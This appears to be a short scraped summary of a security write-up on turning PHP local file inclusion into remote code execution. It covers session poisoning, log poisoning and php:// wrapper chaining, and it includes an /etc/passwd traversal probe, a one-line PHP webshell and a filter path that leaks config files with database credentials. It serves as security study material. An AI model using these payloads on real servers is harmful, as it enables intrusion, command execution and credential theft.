# infosecwriteups - Exploiting File Inclusion: Dot-Dot-Slash to RCE via PHP Sessions, Log Poisoning, Wrapper Chaining
Source: https://infosecwriteups.com/exploiting-file-inclusion-from-dot-dot-slash-to-rce-using-php-sessions-log-poisoning-and-4db1bdf8ad77
Scraped: 2026-11-29 (from search excerpt + technique)

## Progression: traversal -> LFI -> RCE
Starts at `?file=../../etc/passwd` (confirm the read primitive), escalates to RCE via three write-then-include routes:

### 1. PHP session poisoning
- Confirm `PHPSESSID` cookie is set. Session data is stored server-side at `/var/lib/php/sessions/sess_<PHPSESSID>` (or `/var/lib/php5/sess_<id>`).
- Get an attacker-controlled value written into the session (e.g. a `username`/`lang` field the app stores in `$_SESSION`); set it to `<?php system($_GET['c']); ?>`.
- Include the session file: `?file=/var/lib/php/sessions/sess_<PHPSESSID>&c=id`.

### 2. Log poisoning
- Inject PHP via `User-Agent` (or the request line / Referer), then include `/var/log/apache2/access.log` or `/var/log/nginx/access.log`.

### 3. Wrapper chaining
- `php://filter/convert.base64-encode/resource=config.php` to leak source + DB creds.
- `data://`, `php://input`, and `php://filter` CHAINS to reach code execution without a writable file.

## Lesson / pattern
Once you have an LFI that EXECUTES the included file, you need any server-writable location you also control: the PHP session file is the most reliable (every PHP app has one, path is deterministic from the cookie). Log poisoning is the fallback; wrapper chaining is the no-write option. Chain: read source (php://filter) -> find a controllable session field -> poison -> include.
